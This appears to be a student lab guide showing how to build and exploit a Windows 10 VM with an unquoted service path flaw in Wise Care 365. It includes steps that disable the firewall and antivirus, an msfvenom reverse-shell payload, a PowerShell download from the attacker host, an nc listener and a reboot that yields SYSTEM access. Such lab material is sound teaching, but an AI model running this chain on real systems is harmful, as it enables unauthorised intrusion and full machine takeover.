# CVE 50038 
**Software Used:**

Windows 10 base image

Kali Linux base image

Wise Care 365.5.6.7.568

## Build Steps
First setup and network a Windows 10 VM. This will be the target machine that will contain the vulnerability on it. 

Next download the Wise Care Cleaner installer from [here](https://www.exploit-db.com/exploits/50038). Run the installer with default settings. Once installation is finished run this command:

`icacls "C:\Program Files (x86)\Wise" /grant "BUILTIN\Users":W`

Next fully disable Windows Defender Firewalls by opening the Windows Defender Firewall with Advanced Security application, selecting "Windows Defender Firewall Properties" and make sure that the Firewall State is set to "Off" on the Domain Profile, Private Profile, and Public Profile. This will enable the attacker to be able to remote into the Windows 10 box without being blocked by the Firewall.

Now that the security has been turned off, create a base level user account by running the following command:

`net user gandalf gl@mdr1ng /add`

This is the vulnerable user level account the attackers will remote into. (Students have already cracked Gandalf's account in a previous lab.)

For the next step of setting up the vulnerable server you will actually need to make the attacker server before you can proceed. Create, setup, and network a Kali VM. Open a console as root, navigate to the directory `"/var/www/html"` and run the command:

`msfvenom -p windows/x64/shell_reverse_tcp LHOST=(Kali VM's IP address) LPORT=1337 -f exe -o Wise.exe`

This will create the reverse shell payload that the students will need to make to perform the exploit, but is is needed to set up the vulnerable windows 10 box because the file needs to be added to the exceptions list of Windows Defender Antivirus so it doesn't delete or quarantine the payload as soon as the attacker puts it on the vulnerable box or restarts it.

By creating the payload in this directory it can be downloaded onto the windows machine. Back on the Windows 10 box open the Windows Security app and navigate to the Virus and Threat Protection page. Select the "Manage settings" link and set Real-time protection to Off. Then, open a command prompt and run the following command:

`powershell -c "(new-object System.Net.WebClient).DownloadFile('http://(Kali Box's IP Address)/Wise.exe','C:\Program Files (x86)\Wise\Wise.exe')"`

Back in the Windows Security App, scroll further down on the Virus & threat protection settings page until you get to Exclusions. Select "Add or remove exclusions" then "+ Add an exclusion" and navigate to `"C:\Program Files (x86)\Wise\"` and select Wise.exe. Now Windows security will not automatically delete this file when the attacker tries to put it on the Windows 10 box. Manually delete Wise.exe so it will not be there when the attacker attempts this exploit.

Lastly, the gandalf user account will need to have permissions for remote shutdown. To enable this press the windows key + r to open run aned enter:

`secpol.msc`

This will open Local Security Policies. Expand the local policies folder and open the User Rights Assignment folder. Scroll through to find the policy "force shutdown from a remote system". Select this policy and add a user. Enter `PRANCING-PONY\gandalf` and hit ok. Restart the Windows 10 server and the gandalf user account will now be able to remotely restart it.

## Exploitation Steps

On the Kali attacker VM, open a console and SSH into the windows box using the pre-cracked gandalf user credentials:

`ssh gandalf@(Windows 10 IP)`

`gandalf@(Windows 10 IP)'s password: gl@mdr1ng`

After remoting into the Windows 10 box, locate the unquoted service path vulnerability with the command:

~~`wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows\\" | findstr /i /v """`~~ (Could not make `wmic` command to work on a user level account remotely. Will leave breadcrumbs in the storyboard for the attacker on the rough area to look for the vulneability and then they can use either the `dir` or `icacls` commands to find the vulnerable application without the use of `wmic`)

It should return: `"Wise Boot Assistant"           "C:\Program Files (x86)\Wise\Wise Care 365\BootTime.exe"`

Next narrow down which folder in this path users have write permissions in using the command:

`icacls "C:\Program Files (x86)"`

`icacls "C:\Program Files (x86)\Wise"`

etc...

Keep adding on the next folder and running the command again until it returns:

`BUILTIN\Users:(W)`

Now that the write access folder has been located, check what the contents of the folder are with the command:

`dir "C:\Program Files (x86)\Wise`

This should return with the contents of the `"\Wise"` folder which should be another folder `"\Wise Care 365"`

In order for the unquoted service path to execute our payload, the payload will need to be called `Wise.exe` because it will check for the `"\Wise Care 365"` folder but then find Wise the executable first and run it.

Open a new Kali console as root, navigate to the directory `"/var/www/html"` and run the command:

`msfvenom -p windows/x64/shell_reverse_tcp LHOST=(Kali VM's IP address) LPORT=1337 -f exe -o Wise.exe`

This will create the reverse shell payload to be placed in the Unquoted Service Path. 

Next, go back to the SSHd console and download the reverse shell payload from the kali server using the command:

`powershell -c "(new-object System.Net.WebClient).DownloadFile('http://(Kali Box's IP Address)/Wise.exe','C:\Program Files (x86)\Wise\Wise.exe')"`

Then, back on the root console that was used to create the payload, run the command:

`nc -nvlp 1337`

This will have the kali box listen and wait to hear something on the 1337 port which was set as the LPORT in the payload. Return to the console that is SSHd into the Windows 10 box and run the command:

`shutdown /r /t /0`

This will restart the Windows 10 server and when it boots back up it will try to start the Wise Care service, but it will run into the Revers Shell Payload first and execute it with system level permissions. Look back at the other command prompt and it will now look something like this:

![](https://raw.githubusercontent.com/dbelair-champl/DBCapstone/main/unquoted%20service%20path.PNG)

The Unquoted Service Path exploitation has been successfully completed and you now have complete SYSTEM level access to the entire Windows 10 Server.
